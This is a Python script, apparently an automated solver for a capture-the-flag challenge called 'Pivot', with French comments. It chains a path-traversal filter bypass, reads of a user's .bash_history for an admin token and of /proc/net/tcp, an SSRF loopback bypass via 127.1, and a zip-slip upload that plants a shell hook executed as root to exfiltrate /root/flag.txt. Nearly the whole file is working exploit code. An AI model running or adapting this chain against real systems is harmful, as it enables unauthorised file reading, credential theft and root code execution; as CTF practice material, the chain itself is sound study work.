#!/usr/bin/env python3
"""
Pivot (misc, id 98) — solveur automatique.

Enchaînement :
  1. Path traversal dans `read` : le filtre fait `path.replace("../", "")` PUIS
     `unquote(path)`. On envoie ..%2f..%2f..%2f... -> après remplacement il ne
     reste rien à supprimer, puis unquote transforme %2f en /, d'où une remontée
     de /opt/app/files/ vers /.
  2. On lit /home/sysadmin/.bash_history (644) qui contient ADMIN_TOKEN=...
  3. On lit /proc/net/tcp pour trouver le port d'écoute 127.0.0.1 de l'admin
     (uvicorn, uid 1001), par ex. 0x2028 = 8232.
  4. SSRF dans `fetch` : le filtre n'interdit que les hôtes "localhost" et
     "127.0.0.1". `127.1` (ou 0x7f000001, 2130706433) pointe pourtant sur
     loopback et passe.
  5. On POST (via GET curl) /upload?token=...&name=...&data=<zip b64> sur
     l'admin. Le ZIP contient une entrée `../hooks/pwn.sh` : zip-slip qui écrit
     dans /var/lib/backup/hooks. restore.py, lancé en root toutes les 15 s,
     extrait l'archive puis exécute les .sh du dossier hooks en root.
  6. Le hook copie /root/flag.txt vers /opt/app/files/<fichier lisible> et le
     script le relit via le path traversal.

Usage :
  python3 solve.py <host>          (host fourni par docker_status, port TLS 443)
  HOST=... python3 solve.py
"""
import base64
import io
import os
import random
import re
import socket
import ssl
import string
import sys
import time
import urllib.parse
import zipfile

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("HOST", "")
if not HOST:
    raise SystemExit("Usage: solve.py <host>  (ou HOST=... solve.py)")

PORT = 443


class PivotClient:
    def __init__(self, host, port=443):
        ctx = ssl.create_default_context()
        self.sock = ctx.wrap_socket(socket.create_connection((host, port), timeout=15), server_hostname=host)
        self.sock.settimeout(0.5)
        self.buf = b""
        self._read_until(b"> ")

    def _read_until(self, marker=b"> "):
        while not self.buf.endswith(marker):
            try:
                chunk = self.sock.recv(65536)
                if not chunk:
                    break
                self.buf += chunk
            except socket.timeout:
                if self.buf.endswith(marker):
                    break
                # si le prompt n'arrive pas, on rend ce qu'on a au bout de quelques essais
                if len(self.buf) > 0 and not marker:
                    break
                continue
        data, self.buf = self.buf, b""
        return data

    def cmd(self, line):
        self.sock.sendall((line + "\n").encode())
        time.sleep(0.05)
        return self._read_until(b"> ").decode(errors="replace")

    def read(self, rel_to_files):
        return self.cmd("read " + rel_to_files)

    def close(self):
        self.sock.close()


TRAV = "..%2f" * 3  # /opt/app/files/ + ../../../ = /


def main():
    print("[*] Connexion à", HOST)
    c = PivotClient(HOST, PORT)

    # 1. Token admin dans l'historique bash
    hist = c.read(TRAV + "home%2fsysadmin%2f.bash_history")
    m = re.search(r"ADMIN_TOKEN=([0-9a-fA-F]+)", hist)
    if not m:
        print(hist)
        raise SystemExit("ADMIN_TOKEN introuvable")
    token = m.group(1)
    print("[+] ADMIN_TOKEN =", token)

    # 2. Port interne de l'admin panel via /proc/net/tcp
    tcp = c.read(TRAV + "proc%2fnet%2ftcp")
    ports = []
    for line in tcp.splitlines():
        parts = line.split()
        if len(parts) > 3 and parts[3] == "0A":  # LISTEN
            local = parts[1]  # ex: 0100007F:2028
            if ":" in local:
                ip_hex, port_hex = local.split(":")
                port = int(port_hex, 16)
                if ip_hex == "0100007F" and port != 1337:
                    ports.append(port)
    if not ports:
        print(tcp)
        raise SystemExit("Port admin introuvable")
    admin_port = ports[0]
    print("[+] admin panel sur 127.0.0.1:%d (port hex %04x)" % (admin_port, admin_port))

    # 3. ZIP zip-slip -> /var/lib/backup/hooks/*.sh exécuté en root
    suffix = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    out_name = f"agent_g_flag_{suffix}.txt"
    hook = f"""#!/bin/sh
cp /root/flag.txt /opt/app/files/{out_name} 2>/dev/null
chmod 644 /opt/app/files/{out_name} 2>/dev/null
"""
    zbuf = io.BytesIO()
    with zipfile.ZipFile(zbuf, "w", compression=zipfile.ZIP_DEFLATED) as z:
        z.writestr("../hooks/agent_g_pwn.sh", hook)
    zip_b64 = base64.b64encode(zbuf.getvalue()).decode()

    params = urllib.parse.urlencode({
        "token": token,
        "name": f"agent_g_{suffix}.zip",
        "data": zip_b64,
    })
    url = f"http://127.1:{admin_port}/upload?{params}"
    resp = c.cmd("fetch " + url)
    print("[*] Upload via SSRF :", resp.strip().splitlines()[-1][:200])
    time.sleep(1)

    # 4. Attente du passage de restore.py (toutes les 15 s) puis lecture
    flag = None
    for i in range(25):
        content = c.read(TRAV + "opt%2fapp%2ffiles%2f" + out_name)
        m = re.search(r"shellmates\{[^}]+\}", content)
        if m:
            flag = m.group(0)
            break
        if "not found" not in content and "reading files" in content:
            # contenu inattendu mais peut-être encore en cours
            pass
        time.sleep(1.5)

    c.close()
    if flag:
        print("\nFLAG:", flag)
    else:
        raise SystemExit("[-] Le hook n'a pas encore produit le flag (relancer).")


if __name__ == "__main__":
    main()
